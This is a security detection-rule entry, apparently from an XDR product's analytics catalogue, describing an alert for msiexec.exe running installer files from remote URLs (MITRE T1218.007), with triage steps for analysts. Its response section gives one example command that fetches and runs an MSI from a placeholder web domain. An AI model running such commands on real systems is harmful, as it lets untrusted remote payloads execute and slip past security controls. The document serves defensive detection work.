# Uncommon msiexec execution of an arbitrary file from a remote location

ID: analytics/uncommon-msiexec-execution-of-an-arbitrary-file-from-a-remote-location
Severity: Low
Type: analytics_bioc
MITRE: System Binary Proxy Execution: Msiexec (T1218.007)
Tactics: Stealth (TA0005)
Data sources: XDR Agent
Tags: LOLBIN Execution Analytics

Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations.

## Goal

Evading security controls and executing arbitrary files from the web.

## Response

Monitor the command-line arguments of msiexec.exe, For example, the command line msiexec /i http://some_domain.com/www/executable.msi can be legitimate or malicious. Check if the the URL that is encoded in the command line is trusted. Determine if the executed DLL or MSI file is known as legitimate. Confirm whether the initiating process is legitimate and if the user running it knows of its use. Note - the MSI executable can run from other LAN locations, the alert will raise on the WAN connection.

## Variation 1: Suspicious msiexec execution on an internet-facing endpoint

Name: Suspicious msiexec execution on an internet-facing endpoint
Description: Suspicious msiexec execution of an arbitrary file from the web on an internet-facing server.
